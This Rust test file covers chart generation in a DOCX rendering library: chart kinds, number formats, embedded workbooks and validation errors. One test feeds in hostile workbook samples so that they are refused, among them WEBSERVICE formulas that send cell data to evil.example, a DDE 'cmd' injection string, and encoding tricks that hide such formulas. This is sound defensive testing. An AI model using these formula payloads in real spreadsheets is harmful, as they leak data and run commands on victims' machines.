//! Charts: every form is written, the numbers travel along in a workbook,
//! formats follow the language, mistakes are named, and files that hold
//! charts can be changed if their workbooks are harmless.

mod common;

use common::Package;
use common::raw::{HEAD, NS, REL, Raw, p};
use hieratic::zip::{ZipLimits, ZipWriter, read};
use hieratic::{Files, Options};

fn document(rest: &str) -> Result<Package, Vec<String>> {
    let json = format!("{{\"hieratic\": 1, {rest}}}");
    hieratic::render(json.as_bytes(), &Options::default())
        .map(|bytes| Package::open(&bytes))
        .map_err(|e| e.problems().iter().map(ToString::to_string).collect())
}

fn chart(rest: &str) -> Package {
    let p = document(&format!(
        r#""lang": "de-DE", "content": [{{"type": "chart", {rest}}}]"#
    ))
    .unwrap_or_else(|e| panic!("{e:?}"));
    p.assert_sound();
    p
}

fn xml(p: &Package) -> String {
    String::from_utf8(p.parts["word/charts/chart1.xml"].clone()).unwrap()
}

#[track_caller]
fn refused(rest: &str, piece: &str) {
    let found = document(&format!(r#""content": [{{"type": "chart", {rest}}}]"#))
        .err()
        .unwrap_or_default();
    assert!(
        found.len() == 1 && found[0].contains(piece),
        "expected only \"{piece}\" in {found:?}"
    );
}

const TWO: &str = r#""labels": ["a", "b"], "series": [{"name": "one", "values": [1, 2]}]"#;

#[test]
fn every_form_is_written() {
    for (kind, element) in [
        ("column", "c:barChart"),
        ("bar", "c:barChart"),
        ("line", "c:lineChart"),
        ("area", "c:areaChart"),
        ("pie", "c:pieChart"),
        ("donut", "c:doughnutChart"),
        ("doughnut", "c:doughnutChart"),
        ("radar", "c:radarChart"),
    ] {
        let p = chart(&format!(r#""kind": "{kind}", {TWO}"#));
        assert_eq!(
            p.xml("word/charts/chart1.xml").descendants(element).len(),
            1,
            "{kind}"
        );
    }
    let dots = chart(r#""kind": "scatter", "series": [{"points": [[1, 2], [3, 4.5]]}]"#);
    assert!(xml(&dots).contains("<c:scatterChart>"));
    // The same in the words of Kheru.
    let same = chart(r#""kind": "scatter", "series": [{"x": [1, 3], "values": [2, 4.5]}]"#);
    assert_eq!(xml(&dots), xml(&same));
    let circles = chart(r#""kind": "bubble", "series": [{"points": [[1, 2, 10], [3, 4, 20]]}]"#);
    assert!(xml(&circles).contains("<c:bubbleSize>"));
}

#[test]
fn the_words_of_medu_are_understood() {
    let p = chart(
        r#""kind": "column", "labels": ["Q1", "Q2", "Q3", "Q4"],
        "series": [
          { "name": "2025", "values": [120000, 135000, 128000, 160000] },
          { "name": "2026", "values": [140000, 151000, null, 182000] }
        ],
        "format": "currency:EUR", "value-axis": { "title": "Revenue" }, "height": "5cm""#,
    );
    let x = xml(&p);
    // Whole steps: no cents on the axis.
    assert!(x.contains("formatCode=\"#,##0&quot;\u{a0}€&quot;\""), "{x}");
    assert!(x.contains("Revenue"));
    // There is a legend for two series, and columns begin at zero.
    assert!(x.contains("<c:legendPos val=\"b\"/>") && x.contains("<c:min val=\"0\"/>"));
    let extent = p.document().descendants("wp:extent")[0].clone();
    assert_eq!(extent.attr("cy"), Some("1800000"));
}

#[test]
fn the_numbers_travel_along() {
    let p = chart(
        r#""kind": "line", "labels": ["Jan", "Feb"], "series": [{"name": "A & B", "values": [1.5, null]}]"#,
    );
    let book = &p.parts["word/embeddings/Microsoft_Excel_Worksheet1.xlsx"];
    let files = read(book, ZipLimits::default()).unwrap();
    let sheet = files
        .iter()
        .find(|e| e.name == "xl/worksheets/sheet1.xml")
        .unwrap();
    let text = String::from_utf8(sheet.data.clone()).unwrap();
    assert!(
        text.contains("A &amp; B") && text.contains("<v>1.5</v>") && text.contains("Feb"),
        "{text}"
    );
    let rels = String::from_utf8(p.parts["word/charts/_rels/chart1.xml.rels"].clone()).unwrap();
    assert!(
        rels.contains("../embeddings/Microsoft_Excel_Worksheet1.xlsx"),
        "{rels}"
    );
    assert!(xml(&p).contains("<c:externalData r:id=\"rId1\">"));
}

#[test]
fn lying_bars_read_from_the_top() {
    let p = chart(&format!(r#""kind": "bar", {TWO}"#));
    let x = xml(&p);
    let (names, values) = x.split_once("<c:valAx>").unwrap();
    assert!(names.contains("<c:orientation val=\"maxMin\"/>"));
    assert!(values.contains("<c:crosses val=\"max\"/>"));
    // The x axis is the one that lies: that of the values.
    let p = chart(&format!(
        r#""kind": "bar", {TWO}, "x_axis": {{"title": "Values", "max": 5}}"#
    ));
    let x = xml(&p);
    let (_, values) = x.split_once("<c:valAx>").unwrap();
    assert!(values.contains("Values") && values.contains("<c:max val=\"5\"/>"));
    // The other way round if the author says so.
    let p = chart(&format!(
        r#""kind": "bar", {TWO}, "label_axis": {{"reversed": true}}"#
    ));
    assert!(!xml(&p).contains("maxMin"));
}

#[test]
fn formats_follow_the_language() {
    let code = |lang: &str, format: &str| {
        let p = document(&format!(
            r#""lang": "{lang}", "content": [{{"type": "chart", {TWO}, "show_values": true, "format": "{format}"}}]"#
        ))
        .unwrap_or_else(|e| panic!("{e:?}"));
        let labels = p.xml("word/charts/chart1.xml");
        let labels = labels.descendants("c:dLbls")[0]
            .child("c:numFmt")
            .unwrap()
            .clone();
        labels.attr("formatCode").unwrap().to_owned()
    };
    assert_eq!(code("de", "currency:EUR"), "#,##0.00\"\u{a0}€\"");
    assert_eq!(code("en", "currency:USD"), "\"$\"#,##0.00");
    assert_eq!(code("en", "currency:JPY"), "\"¥\"#,##0");
    assert_eq!(code("de", "currency:EUR:0"), "#,##0\"\u{a0}€\"");
    assert_eq!(code("de", "percent:1"), "0.0\"\u{a0}\"%");
    assert_eq!(code("en", "percent"), "0%");
    assert_eq!(code("en", "number:2"), "#,##0.00");
    assert_eq!(code("en", "number"), "#,##0");
    assert_eq!(code("en", "[Red]0.0;-0.0"), "[Red]0.0;-0.0");
    // Without a format the marks show the places the numbers have.
    let p =
        chart(r#""labels": ["a", "b"], "series": [{"values": [1.25, 2]}], "show_values": true"#);
    assert!(xml(&p).contains("formatCode=\"#,##0.00\""));
}

#[test]
fn forms_go_together_on_two_axes() {
    let p = chart(
        r#""kind": "column", "labels": ["a", "b"], "series": [
            {"name": "n", "values": [5200, 6100]},
            {"name": "share", "kind": "line", "axis": "secondary", "dash": "dashed", "values": [0.2, 0.3], "labels": true}],
        "y2_axis": {"format": "percent", "max": 0.5}"#,
    );
    let x = xml(&p);
    assert!(x.contains("<c:barChart>") && x.contains("<c:lineChart>"));
    assert_eq!(x.matches("<c:valAx>").count(), 2);
    assert!(x.contains("<a:prstDash val=\"dash\"/>"));
}

#[test]
fn the_description_holds_the_numbers() {
    let p = chart(
        r#""title": "Umsatz", "labels": ["Q1", "Q2", "Q3"], "series": [{"name": "2026", "values": [1200.5, null, 3]}], "format": "currency:EUR""#,
    );
    let shown = p.document().descendants("wp:docPr")[0].clone();
    assert_eq!(
        shown.attr("descr"),
        Some("Umsatz. 2026: Q1 1.200,50\u{a0}€; Q3 3,00\u{a0}€.")
    );
    let p = chart(&format!(r#"{TWO}, "alt": "Mine""#));
    let shown = p.document().descendants("wp:docPr")[0].clone();
    assert_eq!(shown.attr("descr"), Some("Mine"));
    // It is cut where it would grow without end.
    let many: Vec<String> = (0..4000).map(|i| i.to_string()).collect();
    let names: Vec<String> = (0..4000).map(|i| format!("\"n{i}\"")).collect();
    let p = chart(&format!(
        r#""labels": [{}], "series": [{{"values": [{}]}}]"#,
        names.join(","),
        many.join(",")
    ));
    let shown = p.document().descendants("wp:docPr")[0].clone();
    let text = shown.attr("descr").unwrap();
    assert!(text.chars().count() <= 2000 && text.ends_with('…'));
}

#[test]
fn a_chart_stands_where_a_picture_does() {
    let c = format!(r#"{{"type": "chart", {TWO}, "width": "3cm", "height": "2cm"}}"#);
    let p = document(&format!(
        r#""content": [["in the ", {c}, " line"],
          {{"type": "table", "rows": [[{{"content": [{c}]}}]]}},
          {{"type": "figure", "caption": "One", "content": [{c}]}},
          {{"type": "chart", {TWO}, "width": "50%", "wrap": "square", "x": "right", "y": 0}}]"#
    ))
    .unwrap_or_else(|e| panic!("{e:?}"));
    p.assert_sound();
    assert_eq!(p.document().descendants("c:chart").len(), 4);
    assert_eq!(p.document().descendants("wp:anchor").len(), 1);
    assert!(p.parts.contains_key("word/charts/chart4.xml"));
    assert!(
        p.parts
            .contains_key("word/embeddings/Microsoft_Excel_Worksheet4.xlsx")
    );
}

#[test]
fn values_come_from_data() {
    let p = document(
        r#""data": {"rows": [{"m": "Jan", "v": 3}, {"m": "Feb", "v": 4}], "list": [5, 6]},
        "content": [{"type": "chart", "labels": ["{{rows.0.m}}", "{{rows.1.m}}"],
          "series": [{"name": "a", "values": ["{{rows.0.v}}", "{{rows.1.v}}"]}, {"name": "b", "values": "{{list}}"}]}]"#,
    )
    .unwrap_or_else(|e| panic!("{e:?}"));
    let x = xml(&p);
    assert!(
        x.contains("<c:v>Feb</c:v>") && x.contains("<c:v>4</c:v>") && x.contains("<c:v>6</c:v>")
    );
}

#[test]
fn mistakes_are_named() {
    refused(r#""series": []"#, "at least one series");
    refused(r#""series": [{"values": [1]}]"#, "needs labels");
    refused(
        r#""labels": ["a", "b"], "series": [{"values": [1]}]"#,
        "there are 2 labels but 1 values",
    );
    refused(
        r#""labels": ["a"], "series": [{"values": [1]}, {"name": "b", "values": [2]}]"#,
        "/content/0/series/0/name: several series need names",
    );
    refused(
        r#""kind": "pie", "labels": ["a"], "series": [{"name": "x", "values": [1]}, {"name": "y", "values": [2]}]"#,
        "a pie shows one series",
    );
    refused(
        r#""kind": "pie", "labels": ["a", "b"], "series": [{"values": [1, -1]}]"#,
        "never below zero",
    );
    refused(
        &format!(r#""kind": "pie", {TWO}, "value_axis": {{}}"#),
        "no axes",
    );
    refused(
        &format!(r#""kind": "pie", {TWO}, "stacked": true"#),
        "stand on each other",
    );
    refused(&format!(r#"{TWO}, "hole": 50"#), "belongs to a \"donut\"");
    refused(&format!(r#"{TWO}, "smooth": true"#), "belongs to lines");
    refused(&format!(r#"{TWO}, "format": "curency:EUR""#), "currency");
    refused(
        &format!(r#"{TWO}, "format": "numbr:0""#),
        "not a way to write numbers",
    );
    refused(&format!(r#"{TWO}, "format": "currency""#), "needs its code");
    refused(
        &format!(r#"{TWO}, "format": "currency:\"x""#),
        "needs its code",
    );
    refused(
        &format!(r#"{TWO}, "value_axis": {{"min": 3, "max": 2}}"#),
        "below its end",
    );
    refused(
        &format!(r#"{TWO}, "label_axis": {{"min": 3}}"#),
        "names on it",
    );
    refused(
        &format!(r#"{TWO}, "value_axis": {{}}, "y_axis": {{}}"#),
        "given twice",
    );
    refused(&format!(r#"{TWO}, "y2_axis": {{}}"#), "no series uses");
    refused(
        &format!(r#"{TWO}, "categories": ["a", "b"]"#),
        "the same as \"labels\"",
    );
    refused(&format!(r#"{TWO}, "x": 3"#), "floating chart");
    refused(&format!(r#"{TWO}, "width": "1mm""#), "half an inch");
    refused(
        r#""kind": "scatter", "series": [{"points": [[1, 2, 3]]}]"#,
        "/content/0/series/0/points/0: a point is written as [x, y]",
    );
    refused(
        r#""labels": ["a"], "series": [{"values": [1e16]}]"#,
        "too large to be exact",
    );
    refused(
        r#""labels": ["a", "b"], "series": [{"values": [0, 5]}], "value_axis": {"log": 10}"#,
        "no place for zero",
    );
    refused(
        r#""kind": "bar", "labels": ["a"], "series": [{"name": "x", "values": [1]}, {"name": "y", "kind": "line", "values": [1]}]"#,
        "go together",
    );
    refused(
        &format!(r#"{TWO}, "labels": {{"position": "above"}}"#).replacen(
            "\"labels\"",
            "\"categories\"",
            1,
        ),
        "no place \"above\"",
    );
    let long = vec!["1"; 5000].join(",");
    refused(
        &format!(r#""kind": "scatter", "series": [{{"values": [{long}], "x": [{long}]}}]"#),
        "holds at most",
    );
}

// ----- charts in files that are changed -----

const BOOK: &str = "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet";

fn workbook(parts: &[(&str, &str)]) -> Vec<u8> {
    let mut zip = ZipWriter::new();
    zip.add(
        "[Content_Types].xml",
        format!(r#"{HEAD}<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/></Types>"#).as_bytes(),
    )
    .unwrap();
    for (name, text) in parts {
        zip.add(name, text.as_bytes()).unwrap();
    }
    zip.finish().unwrap()
}

/// A file with one chart, whose relationships and workbook are given.
fn with_chart(title: &str, link: &str, kind: &str, book: &[u8]) -> Vec<u8> {
    let mut raw = Raw::new(&format!(
        r#"{}<w:p><w:r><w:drawing><wp:inline><wp:extent cx="900000" cy="900000"/><wp:docPr id="1" name="c"/><a:graphic><a:graphicData uri="http://schemas.openxmlformats.org/drawingml/2006/chart"><c:chart xmlns:c="http://schemas.openxmlformats.org/drawingml/2006/chart" r:id="rId7"/></a:graphicData></a:graphic></wp:inline></w:drawing></w:r></w:p>"#,
        p("old text {{n}}")
    ))
    .link("rId7", "chart", "charts/chart1.xml", false);
    raw.types = format!(
        r#"<Default Extension="xlsx" ContentType="{kind}"/><Override PartName="/word/charts/chart1.xml" ContentType="application/vnd.openxmlformats-officedocument.drawingml.chart+xml"/>"#
    );
    let raw = raw
        .part(
            "word/charts/chart1.xml",
            &format!(
                r#"{HEAD}<c:chartSpace xmlns:c="http://schemas.openxmlformats.org/drawingml/2006/chart" {NS}><c:chart><c:title><c:tx><c:rich><a:p><a:r><a:t>{title}</a:t></a:r></a:p></c:rich></c:tx></c:title></c:chart><c:externalData r:id="rId1"/></c:chartSpace>"#
            ),
        )
        .part(
            "word/charts/_rels/chart1.xml.rels",
            &format!(
                r#"{HEAD}<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">{link}</Relationships>"#
            ),
        );
    let file = raw.file();
    let mut zip = ZipWriter::new();
    for entry in read(&file, ZipLimits::default()).unwrap() {
        zip.add(&entry.name, &entry.data).unwrap();
    }
    zip.add("word/embeddings/book.xlsx", book).unwrap();
    zip.finish().unwrap()
}

fn own() -> String {
    format!(r#"<Relationship Id="rId1" Type="{REL}/package" Target="../embeddings/book.xlsx"/>"#)
}

fn change(file: Vec<u8>) -> Result<Package, Vec<String>> {
    let mut files = Files::new();
    files.insert("f.docx", file);
    let options = Options {
        files,
        ..Options::default()
    };
    hieratic::render(
        br#"{"hieratic": 1, "edit": "f.docx", "data": {"n": 1}, "changes": [{"replace": {"old text": "new text"}}, {"fill": true}]}"#,
        &options,
    )
    .map(|bytes| Package::open(&bytes))
    .map_err(|e| e.problems().iter().map(ToString::to_string).collect())
}

#[test]
fn a_file_with_a_chart_is_changed() {
    let book = workbook(&[("xl/workbook.xml", "<workbook/>")]);
    let p = change(with_chart("Title", &own(), BOOK, &book)).unwrap_or_else(|e| panic!("{e:?}"));
    assert!(p.text().contains("new text"));
    // The chart and its numbers are passed on as they were.
    assert_eq!(p.parts["word/embeddings/book.xlsx"], book);
    assert!(xml(&p).contains("Title"));
    // What Hieratic writes itself can be changed as well.
    let made = hieratic::render(
        format!(
            r#"{{"hieratic": 1, "content": ["old text {{{{n}}}}", {{"type": "chart", {TWO}}}]}}"#
        )
        .as_bytes(),
        &Options::default(),
    )
    .unwrap();
    assert!(change(made).is_ok());
}

#[test]
fn a_workbook_that_is_more_than_numbers_is_refused() {
    let plain = workbook(&[("xl/workbook.xml", "<workbook/>")]);
    let check = |title: &str, link: &str, kind: &str, book: &[u8], piece: &str| {
        let found = change(with_chart(title, link, kind, book))
            .err()
            .unwrap_or_default();
        assert!(
            found.len() == 1 && found[0].contains(piece),
            "expected \"{piece}\" in {found:?}"
        );
    };
    // Numbers from a file elsewhere.
    let outside = format!(
        r#"<Relationship Id="rId1" Type="{REL}/oleObject" Target="file:///C:/x.xlsx" TargetMode="External"/>"#
    );
    check(
        "t",
        &outside,
        BOOK,
        &plain,
        "other than a workbook of its own",
    );
    let outside = outside.replace("oleObject", "package");
    check(
        "t",
        &outside,
        BOOK,
        &plain,
        "other than a workbook of its own",
    );
    // Something that is not said to be a plain workbook.
    check(
        "t",
        &own(),
        "application/x-odd",
        &plain,
        "other than a workbook of its own",
    );
    check(
        "t",
        &own(),
        "application/vnd.ms-excel.sheet.macroEnabled.12",
        &plain,
        "macros",
    );
    // What the workbook holds.
    let rels = |kind: &str, target: &str, mode: &str| {
        format!(
            r#"{HEAD}<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="{REL}/{kind}" Target="{target}"{mode}/></Relationships>"#
        )
    };
    for (name, text, piece) in [
        ("xl/vbaProject.bin", String::new(), "macros or controls"),
        (
            "xl/externalLinks/externalLink1.xml",
            "<a/>".into(),
            "from elsewhere",
        ),
        ("xl/connections.xml", "<a/>".into(), "from elsewhere"),
        ("xl/embeddings/x.bin", String::new(), "from elsewhere"),
        (
            "xl/_rels/workbook.xml.rels",
            rels("externalLink", "l.xml", ""),
            "from elsewhere",
        ),
        (
            "xl/_rels/workbook.xml.rels",
            rels(
                "image",
                "http://evil.example/x.png",
                r#" TargetMode="External""#,
            ),
            "from elsewhere",
        ),
        (
            "xl/worksheets/_rels/s.xml.rels",
            rels("hyperlink", "file:///c:/x", r#" TargetMode="External""#),
            "from elsewhere",
        ),
    ] {
        check("t", &own(), BOOK, &workbook(&[(name, &text)]), piece);
    }
    check("t", &own(), BOOK, b"no archive", "cannot be read");
    // Another kind of relationship does not lead past the check.
    for kind in [
        "http://example.com/whatever".to_owned(),
        format!("{REL}/image"),
        format!("{REL}/package "),
    ] {
        let link =
            format!(r#"<Relationship Id="rId1" Type="{kind}" Target="../embeddings/book.xlsx"/>"#);
        check("t", &link, BOOK, &plain, "other than a workbook of its own");
    }
    // Cells that fetch something, however they are written.
    for formula in [
        r#"WEBSERVICE("http://evil.example/?"&amp;A2)"#,
        r#"1+_xlfn.IMAGE("http://evil.example/x")"#,
        r#"RTD("prog.id","evil","x")"#,
        "&#87;EBSERVICE (A1)",
        "WEB<!-- x -->SERVICE(A1)",
        "<![CDATA[WEBSERVICE(A1)]]>",
        "cmd|' /c calc'!A0",
        // An apostrophe in the name of a column is no quote.
        r#"T1[a'#]&amp;WEBSERVICE("http://evil.example/?"&amp;A2)"#,
        r#"T1[[#All],[a']]]&amp;WEBSERVICE(A2)"#,
        "'open&amp;WEBSERVICE(A2)",
        "T1[open&amp;WEBSERVICE(A2)",
        // Handed over by its name alone.
        "_xlfn.BYROW(A1:A2,_xleta.WEBSERVICE)",
        "_xlfn.BYCOL(A1:A2, _xlfn._xleta.SUM)",
        "A1+_xleta.IMAGE",
    ] {
        for (name, text) in [
            (
                "xl/worksheets/sheet1.xml",
                format!("<x:worksheet><x:c><x:f>{formula}</x:f></x:c></x:worksheet>"),
            ),
            (
                "xl/workbook.xml",
                format!("<workbook><definedName name=\"a\">{formula}</definedName></workbook>"),
            ),
        ] {
            check(
                "t",
                &own(),
                BOOK,
                &workbook(&[(name, &text)]),
                "calculates with",
            );
        }
    }
    // Brackets in attributes, names that promise something else, and
    // encodings in which formulas could not be seen.
    let hidden = "<x><f y=\">\">WEBSERVICE(A1)</f></x>";
    for (name, text, piece) in [
        ("xl/worksheets/sheet1.xml", hidden, "calculates with"),
        (
            "xl/worksheets/sheet1.xml",
            "<x><f y='/>'>WEBSERVICE(A1)</f></x>",
            "calculates with",
        ),
        (
            "xl/worksheets/my-sharedstrings.xml",
            hidden,
            "calculates with",
        ),
        ("xl/worksheets/sheet1.png", hidden, "calculates with"),
        ("xl/worksheets/sheet1.bin", hidden, "calculates with"),
        (
            "xl/worksheets/sheet1.xml",
            "<!DOCTYPE x [<!ENTITY a \"<f>WEBSERVICE(A1)</f>\">]><x>&a;</x>",
            "calculates with",
        ),
        (
            "xl/worksheets/sheet1.xml",
            "<?xml version=\"1.0\" encoding=\"UTF-7\"?><x>+ADw-f+AD4-WEBSERVICE(A1)+ADw-/f+AD4-</x>",
            "UTF-8",
        ),
        ("xl/worksheets/sheet1.xml", "<\0x\0>\0<\0f\0>\0W\0", "UTF-8"),
        ("xl/worksheets/sheet1.xml", "<x><f y=\"", "calculates with"),
        // Formulas in attributes.
        (
            "xl/worksheets/sheet1.xml",
            r#"<x><cfvo type="formula" val="LEN(WEBSERVICE(A1))"/></x>"#,
            "calculates with",
        ),
        (
            "xl/pivotCache/pivotCacheDefinition1.xml",
            r#"<x><cacheField name="a" formula="WEBSERVICE(A1)"></cacheField></x>"#,
            "calculates with",
        ),
    ] {
        check("t", &own(), BOOK, &workbook(&[(name, text)]), piece);
    }
    let panes = rels("webextensiontaskpanes", "t.xml", "");
    check(
        "t",
        &own(),
        BOOK,
        &workbook(&[("_rels/.rels", &panes)]),
        "does not know",
    );
    // What works with the numbers alone is fine, and so is text that
    // looks like a formula.
    let fine = workbook(&[
        (
            "xl/worksheets/sheet1.xml",
            r#"<worksheet><c><f t="shared">SUM( A1:B2 )+_xlfn.IFS(A1&gt;1,"WEBSERVICE(x)")*'a|b'!A1+SUM(T1[it''s (x|y)])</f></c><c><is><t>WEBSERVICE(A1)</t></is></c></worksheet>"#,
        ),
        (
            "xl/sharedStrings.xml",
            "<sst><si><t>see IMAGE (left)</t></si></sst>",
        ),
    ]);
    change(with_chart("t", &own(), BOOK, &fine)).unwrap_or_else(|e| panic!("{e:?}"));
    // A placeholder is filled, or told if there is nothing for it.
    check(
        "Sales {{year}}",
        &own(),
        BOOK,
        &plain,
        "{{year}} (in a chart)",
    );
    // Only charts bring a workbook.
    let raw = Raw::new(&p("old text"))
        .link("rId5", "package", "embeddings/book.xlsx", false)
        .part("word/embeddings/book.xlsx", "x");
    let found = change(raw.file()).err().unwrap_or_default();
    assert!(
        found.len() == 1 && found[0].contains("embedded object"),
        "{found:?}"
    );
}

#[test]
fn workbooks_share_one_limit() {
    // A workbook that unpacks to far more than the limit of the file.
    let zeros = " ".repeat(60 << 20);
    let book = workbook(&[
        ("xl/a.xml", &zeros),
        ("xl/b.xml", &zeros),
        ("xl/c.xml", &zeros),
    ]);
    let found = change(with_chart("t", &own(), BOOK, &book))
        .err()
        .unwrap_or_default();
    assert!(
        found.len() == 1 && found[0].contains("cannot be read"),
        "{found:?}"
    );
}

#[test]
fn charts_stand_in_headers_notes_and_boxes() {
    let chart = r#"{"type": "chart", "kind": "column", "height": "3cm", "categories": ["a"], "series": [{"name": "S", "values": [3]}]}"#;
    let p = common::render(&format!(
        r#"{{"hieratic": 1, "page": {{"header": [{{"type": "paragraph", "drop_cap": 2, "text": "Head"}}, {chart}]}},
            "content": [["a", {{"type": "footnote", "content": ["n", {chart}, {{"type": "ellipse", "width": 20, "height": 20}}]}}],
            {{"type": "section", "content": ["b"]}}, {{"type": "textbox", "width": "7cm", "content": [{chart}]}}]}}"#
    ));
    // Each place points at its chart from its own part, and the header of
    // several sections stores its chart once.
    let mut targets = std::collections::BTreeSet::new();
    let heads = p.parts.keys().cloned();
    let heads = heads.filter(|n| n.starts_with("word/_rels/header"));
    let heads: Vec<String> = heads.collect();
    assert!(heads.len() > 1);
    for name in &heads {
        for rel in p.xml(name).elements() {
            targets.insert(rel.attr("Target").unwrap().to_owned());
        }
    }
    assert_eq!(targets.len(), 1, "{targets:?}");
    let notes = p.xml("word/_rels/footnotes.xml.rels");
    assert!(
        notes
            .elements()
            .any(|r| r.attr("Target").unwrap().starts_with("charts/"))
    );
    let charts = p
        .parts
        .iter()
        .filter(|(n, _)| n.starts_with("word/charts/chart"));
    assert_eq!(charts.count(), 3);
}

fn document_text(p: &Package) -> String {
    String::from_utf8(p.parts["word/document.xml"].clone()).unwrap()
}

/// The only workbook of a file with one chart, as text of its sheet.
fn sheet(p: &Package) -> String {
    let (_, book) = p
        .parts
        .iter()
        .find(|(name, _)| name.ends_with(".xlsx"))
        .expect("a workbook");
    let parts = read(book, ZipLimits::default()).unwrap();
    let sheet = parts
        .iter()
        .find(|part| part.name == "xl/worksheets/sheet1.xml")
        .unwrap();
    String::from_utf8(sheet.data.clone()).unwrap()
}

#[test]
fn a_waterfall_leads_from_sum_to_sum() {
    let p = chart(
        r#""kind": "waterfall", "labels": ["Umsatz", "Material", "Gewinn"],
           "series": [{"name": "Mio.", "values": [48.6, -20.9, null]}],
           "totals": ["Umsatz", "Gewinn"]"#,
    );
    // What the label says is worked out, and the workbook works it out too.
    assert!(xml(&p).contains("27,7"), "{}", xml(&p));
    assert!(sheet(&p).contains("<f>"), "{}", sheet(&p));
    assert!(document_text(&p).contains("Gewinn 27,7"));
}

#[test]
fn values_are_counted_in_ranges() {
    let p = chart(
        r#""kind": "histogram", "bin_width": 10, "series": [{"values": [1, 9, 10, 15, 19, 30]}]"#,
    );
    let x = xml(&p);
    for name in ["0\u{2013}9", "10\u{2013}19", "20\u{2013}29", "30\u{2013}39"] {
        assert!(x.contains(&format!("<c:v>{name}</c:v>")), "{name} in {x}");
    }
    let counted: Vec<String> = p
        .xml("word/charts/chart1.xml")
        .descendants("c:val")
        .iter()
        .flat_map(|v| v.descendants("c:v"))
        .map(|v| v.text())
        .collect();
    assert_eq!(counted, ["2", "3", "0", "1"]);
}

#[test]
fn a_pareto_chart_sorts_and_adds_up() {
    let p = chart(
        r#""kind": "pareto", "labels": ["a", "b", "c"],
           "series": [{"name": "Fehler", "values": [10, 60, 30]}]"#,
    );
    let x = p.xml("word/charts/chart1.xml");
    let values: Vec<String> = x
        .descendants("c:val")
        .iter()
        .flat_map(|v| v.descendants("c:v"))
        .map(|v| v.text())
        .collect();
    assert_eq!(values, ["60", "30", "10", "0.6", "0.9", "1"]);
    // Word measures columns by the other axis if theirs is taken away.
    let first = &x.descendants("c:valAx")[0];
    assert_eq!(first.descendants("c:delete")[0].attr("val"), Some("0"));
    assert!(sheet(&p).contains("SUM("));
}

#[test]
fn boxes_and_funnels_are_described() {
    let p = chart(
        r#""kind": "box_plot", "labels": ["A"],
           "series": [{"name": "Zeit", "samples": [[1, 2, 3, 4, 5, 60]]}]"#,
    );
    let text = document_text(&p);
    assert!(
        text.contains("Zeit. A: Median 3,5 (1,8 \u{2013} 18,8; 1 \u{2013} 18,8)."),
        "{text}"
    );
    let p = chart(r#""kind": "funnel", "labels": ["A", "B"], "series": [{"values": [200, 50]}]"#);
    assert!(document_text(&p).contains("B 50"));
}

#[test]
fn what_such_a_chart_cannot_show_is_named() {
    refused(
        r#""kind": "waterfall", "labels": ["a", "b"], "series": [{"values": [1, null]}]"#,
        "this step has no value",
    );
    refused(
        r#""kind": "waterfall", "labels": ["alpha"], "series": [{"values": [1]}], "totals": ["alpa"]"#,
        "did you mean \"alpha\"?",
    );
    refused(
        r#""kind": "funnel", "labels": ["a", "b"], "series": [{"values": [1, -1]}]"#,
        "below zero",
    );
    refused(
        r#""kind": "pareto", "labels": ["a"], "series": [{"values": [1]}, {"values": [1]}]"#,
        "shows one series",
    );
    refused(
        r#""kind": "histogram", "labels": ["a"], "series": [{"values": [1, 2]}]"#,
        "a histogram does not use this",
    );
    refused(
        r#""kind": "histogram", "bin_width": 0.000001, "series": [{"values": [1, 2000]}]"#,
        "bin_width",
    );
    refused(
        r#""kind": "box_plot", "labels": ["a"], "series": [{"values": [1]}]"#,
        "a box plot does not use this",
    );
}

const PARTS: &str = r##""tree": [
    {"name": "Europa", "children": [
        {"name": "Spanien", "value": 6}, {"name": "Frankreich", "value": 14}]},
    {"name": "Asien", "value": 24, "color": "#f2c14e"}]"##;

#[test]
fn parts_of_parts_are_drawn_twice() {
    for (kind, layout) in [("sunburst", "sunburst"), ("treemap", "treemap")] {
        let p = chart(&format!(r#""kind": "{kind}", "title": "Umsatz", {PARTS}"#));
        let name = "word/charts/chartEx1.xml";
        let x = p.xml(name);
        assert_eq!(x.descendants("cx:series")[0].attr("layoutId"), Some(layout));
        // The largest comes first, and each row is one part that has none.
        let sizes: Vec<String> = x
            .descendants("cx:numDim")
            .iter()
            .flat_map(|d| d.descendants("cx:pt"))
            .map(|v| v.text())
            .collect();
        assert_eq!(sizes, ["24", "14", "6"]);
        assert!(sheet(&p).contains("<v>24</v>"));
        let text = document_text(&p);
        assert!(text.contains("Asien 24"), "{text}");
        assert!(text.contains("Europa 20 (Spanien 6; Frankreich 14)"));
        // Programs that do not know the kind draw shapes.
        let d = p.xml("word/document.xml");
        assert_eq!(d.descendants("mc:Choice")[0].attr("Requires"), Some("cx1"));
        let drawn = &d.descendants("mc:Fallback")[0];
        let written: String = drawn.descendants("w:t").iter().map(|t| t.text()).collect();
        for name in ["Umsatz", "Asien", "Frankreich", "Spanien"] {
            assert!(written.contains(name), "{name} in {written}");
        }
    }
}

#[test]
fn mistakes_in_parts_are_named() {
    let tree = |parts: &str| format!(r#""kind": "treemap", "tree": [{parts}]"#);
    for (parts, says) in [
        ("", "needs its parts"),
        (r#"{"name": "a"}"#, "the part has no size"),
        (r#"{"name": "a", "value": 0}"#, "a number above zero"),
        (r#"{"name": " ", "value": 1}"#, "has no name"),
        (
            r#"{"name": "a", "value": 1}, {"name": "a", "value": 2}"#,
            "the same name",
        ),
        (
            r#"{"name": "a", "value": 5, "children": [{"name": "b", "value": 4}]}"#,
            "add up to 4",
        ),
    ] {
        refused(&tree(parts), says);
    }
    let deep = (0..9).fold(r#"{"name": "x", "value": 1}"#.to_owned(), |inner, _| {
        format!(r#"{{"name": "x", "children": [{inner}]}}"#)
    });
    refused(&tree(&deep), "more than 8 levels");
    let many: Vec<String> = (0..501)
        .map(|i| format!(r#"{{"name": "n{i}", "value": 1}}"#))
        .collect();
    refused(&tree(&many.join(",")), "at most 500 parts");
    refused(
        &format!(r#""kind": "sunburst", "stacked": true, {PARTS}"#),
        "a sunburst does not use this",
    );
}
